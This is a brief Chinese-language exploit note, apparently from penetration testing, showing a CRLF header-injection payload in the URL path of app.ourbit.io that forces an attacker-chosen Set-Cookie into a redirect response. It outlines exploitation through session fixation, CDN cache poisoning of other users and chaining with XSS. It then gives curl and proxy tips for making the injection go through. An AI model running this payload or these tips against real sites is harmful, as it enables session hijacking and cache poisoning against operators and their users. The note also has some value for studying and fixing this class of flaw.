# 路径 CRLF → 响应头注入 → 任意 Set-Cookie

## 请求
```
GET /%0d%0aSet-Cookie:inj131880=1;%20Path=/;%20HttpOnly HTTP/1.1
Host: app.ourbit.io
```
（`%0d%0a` 在到达 301 重定向逻辑时被还原成真实 CRLF，后续内容被当作新响应头解析）

## 响应
```
HTTP/2 301
location: https://app.ourbit.io/  <- 路径被回填进 Location
set-cookie: inj131880=1; Path=/; HttpOnly
```
自造的 `inj131880=1` 被下游（浏览器/中间缓存）当作服务端下发的 Cookie。

## 判据
- 响应头里出现**由请求路径注入的**自定义 Set-Cookie；
- 同一请求去掉 `%0d%0a` 段后该头消失（对照）；
- 注意用 `curl -D -` 看原始头，`-i` 在 HTTP/2 下仍能看到。

## 利用面
- 会话固定/覆盖：若目标 Cookie 名与真实会话同名，可直接改写；
- 缓存投毒：中间的 CDN 若按 301 缓存响应头，可投毒到其他用户；
- 配合 XSS 提升为持久化控制。

## 失败常见原因
- 走代理 → 代理会拒绝/改写含 CRLF 的请求行，返回 400 或 000，**必须 `--noproxy '*'`**；
- nginx 默认 `ignore_invalid_headers on` 会吃掉续行，此时不成立；
- 用 `--path-as-is` 关掉 curl 自身的路径规范化：`curl --path-as-is`，
  否则 curl 会先编码/规整 `%0d%0a`。